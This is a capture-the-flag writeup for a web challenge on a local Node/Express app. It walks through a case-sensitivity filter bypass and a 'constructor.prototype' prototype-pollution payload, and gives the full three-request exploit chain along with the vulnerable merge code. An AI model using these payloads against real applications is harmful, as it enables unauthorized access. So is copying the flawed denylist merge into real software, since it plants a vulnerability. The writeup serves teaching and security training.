# Who Let Grape Cook? — Official Writeup

**Category:** Web  
**Author:** `7hund3rb1z`  
**Flag Format:** `L3M0N{<32_hex_chars>}`  

---

## 1. Reconnaissance

Opening `http://localhost:3000` presents the **L3M0N Broadcast Tower — Station Schedule Monitor** CRT console (`build/public/`):
* **Kitchen Series:** Browse and filter Studio A culinary episodes (`name`, `status`, `createdAt`).
* **Game Series:** Lists Arcade Desk game programs, including the upcoming **Flappy Lemon** broadcast.
* **Broadcast Schedule:** Clickable transponder feeds:
  * **CH 01 (`Studio A`):** `L3M0N Kitchen Series` (`ON AIR`).
  * **CH 02 (`Arcade Desk`):** `Flappy Lemon` (`UPCOMING`).
  * **CH 03 (`The Night Kitchen`):** `Late-Night Citrus R&D (Unauthorized)` (`RESTRICTED`). Selecting this row requests `GET /api/archive/recipes` and returns `403 — Access Denied`.
  * **CH 04 (`Tower Ops`):** `Uplink Carrier & Signal Health` (`ACTIVE`).
* **Console Settings:** Updates persisted display preferences via `POST /api/settings`.

Inspecting the bundled source (`who-let-grape-cook.zip`) reveals the backend endpoints (`build/src/app.js`):

| Endpoint | Validation / Auth |
|---|---|
| `GET /api/schedule`, `GET /api/games` | Public |
| `GET /api/episodes` | Public (excludes `status: "classified"`) |
| `POST /api/episodes/filter` | Field allowlist: `name`, `status`, `createdAt` |
| `GET /api/settings`, `POST /api/settings` | Public (reads/updates `console_settings` row `id: 1`) |
| `GET /api/archive/recipes` | Requires `X-Studio-Key` header and clearance attributes |

`GET /api/episodes` returns 4 public rows (`getPublicEpisodes()` filters out `status: "classified"`). A 5th seeded row, `LOG-NK03` (`status: "classified"`), holds the per-instance `STUDIO_CALIBRATION_KEY`.

---

## 2. Inspecting the Backend Source

1. **Archive Gate (`build/src/vault.js`):**
   ```js
   const validatedFilter = buildFilterQuery(rawQuery || {});
   const context = { ...validatedFilter };

   const hasValidKey  = typeof studioKeyHeader === "string" &&
                        studioKeyHeader.trim() === getStudioKey();
   const hasClearance = context.testKitchenAccess === true &&
                        context.chefRole === "head-grape";

   if (hasValidKey && hasClearance) { /* return GRAPE-00 incl. flag */ }
   ```
   - `getStudioKey()` is generated once at process startup.
   - `hasClearance` reads `context.testKitchenAccess` and `context.chefRole` through the prototype chain of a plain `{ ...validatedFilter }` object.

2. **Case-Sensitivity Differential (`build/src/queryBuilder.js` vs. `build/src/catalog.js`):**
   - `buildFilterQuery` checks `if (rawOptions.status === "classified")` using case-sensitive JavaScript strict equality (`===`).
   - `searchEpisodes` queries SQLite via MikroORM `QueryBuilder` using case-insensitive comparison (`LOWER(e.status) = LOWER(?)`).
   - Any mixed-case string (such as `"Classified"`) passes `buildFilterQuery` and matches `LOG-NK03` in SQLite, exposing `STUDIO_CALIBRATION_KEY`.

3. **Prototype Pollution via `mergeConfig` (`build/src/optionsHelper.js` & `build/src/app.js`):**
   ```js
   const BLOCKED_KEYS = new Set(["__proto__"]);

   function isObject(value) {
     return value !== null && typeof value === "object" && !Array.isArray(value);
   }

   function mergeConfig(target, source) {
     if (!isObject(source)) return target;
     for (const key in source) {
       if (BLOCKED_KEYS.has(key)) continue;
       const value = source[key];
       if (isObject(value)) {
         const existing = target[key];
         if (
           !existing ||
           (typeof existing !== "object" && typeof existing !== "function")
         ) {
           target[key] = {};
         }
         mergeConfig(target[key], value);
       } else {
         target[key] = value;
       }
     }
     return target;
   }
   ```
   Three defects combine:
   * **Incomplete denylist:** `"__proto__"` is blocked, while `"constructor"` and `"prototype"` are allowed.
   * **`for...in` without `Object.hasOwn`:** Inherited enumerable properties are merged.
   * **Function-preserving target initialization:** `target["constructor"]` resolves to the built-in `Object` constructor (`typeof existing === "function"`), so `mergeConfig` preserves it instead of replacing it with `{}`. Recursing into `Object` → `prototype` writes directly onto `Object.prototype`.
   * **Persistence behavior (`build/src/app.js`):** `POST /api/settings` persists the four allowlisted columns via parameterized SQL (`req.em.getConnection().execute("UPDATE console_settings ...", [...])`), preventing MikroORM's Unit of Work from enumerating polluted `Object.prototype` properties during updates.
   * **Query-string note:** Express `4.22+` (`qs`) defines `__proto__` / `constructor` as own enumerable properties on `req.query`, so `buildFilterQuery` rejects query-string pollution attempts on `/api/archive/recipes` with `403`. `POST /api/settings` (`mergeConfig`) is the intended Stage 2 entry point.

---

## 3. Exploitation

### Intended Solve: Three Sequential Requests (Burp Suite Repeater)

> **Note:** Both `STUDIO_CALIBRATION_KEY` and `Object.prototype` state are per-process. Run all three requests against the same running server instance.

1. **Stage 1 — Leak `STUDIO_CALIBRATION_KEY` via case mismatch:**
   ```http
   POST /api/episodes/filter HTTP/1.1
   Host: localhost:3000
   Content-Type: application/json

   {"status":"Classified"}
   ```
   Response (`200 OK`) returns `LOG-NK03` containing:
   ```text
   Calibration Token: <STUDIO_CALIBRATION_KEY>
   ```

2. **Stage 2 — Pollute `Object.prototype` via `POST /api/settings`:**
   ```http
   POST /api/settings HTTP/1.1
   Host: localhost:3000
   Content-Type: application/json

   {"constructor":{"prototype":{"testKitchenAccess":true,"chefRole":"head-grape"}}}
   ```
   *(Ensure Repeater's **Update Content-Length** option is enabled.)*  
   Response returns `200 OK` (`{"status":"saved","settings":{...}}`) while setting `Object.prototype.testKitchenAccess = true` and `Object.prototype.chefRole = "head-grape"`.

3. **Stage 3 — Unlock The Night Kitchen archive:**
   ```http
   GET /api/archive/recipes HTTP/1.1
   Host: localhost:3000
   X-Studio-Key: <STUDIO_CALIBRATION_KEY>
   ```
   Response returns `200 OK` (`"unlocked": true`) with `GRAPE-01`, `GRAPE-02`, and `GRAPE-00` containing the `L3M0N{<32_hex_chars>}` flag in `flag` and `ingredients[2]`.

---

## 4. Common Pitfalls & Root Causes

| Symptom | Cause | Fix |
|---|---|---|
| Stage 1 → `403 {"error":"Access denied: classified studio records are restricted"}` | Used exact lowercase `"classified"` | Use `"Classified"`, `"CLASSIFIED"`, or `" classified"` |
| Stage 2 → `400 {"error":"Settings payload must be a JSON object"}` | Truncated body / `Content-Length` mismatch | Enable **Update Content-Length** in Repeater |
| Stage 3 → `403 {"error":"Unknown filter field: constructor"}` | Attempted query-string pollution on `req.query` | Use `POST /api/settings` (`mergeConfig`) for Stage 2 |
| Stage 3 → `403 {"error":"Access Denied: ..."}` | Server restarted between stages or `X-Studio-Key` omitted | Re-run Stages 1–3 against the same process |

| Gate | Bypass | Root Cause |
|---|---|---|
| `rawOptions.status === "classified"` | `"Classified"` | Case-sensitive `===` vs. SQLite `LOWER()` (`queryBuilder.js` vs. `catalog.js`) — **CWE-178 / CWE-863** |
| `context.testKitchenAccess === true` & `context.chefRole === "head-grape"` | `constructor.prototype` via `mergeConfig` | `for...in` without `Object.hasOwn`, incomplete `BLOCKED_KEYS`, function-preserving target init (`optionsHelper.js`) + plain-object inheritance (`vault.js`) — **CWE-1321 / CWE-284** |
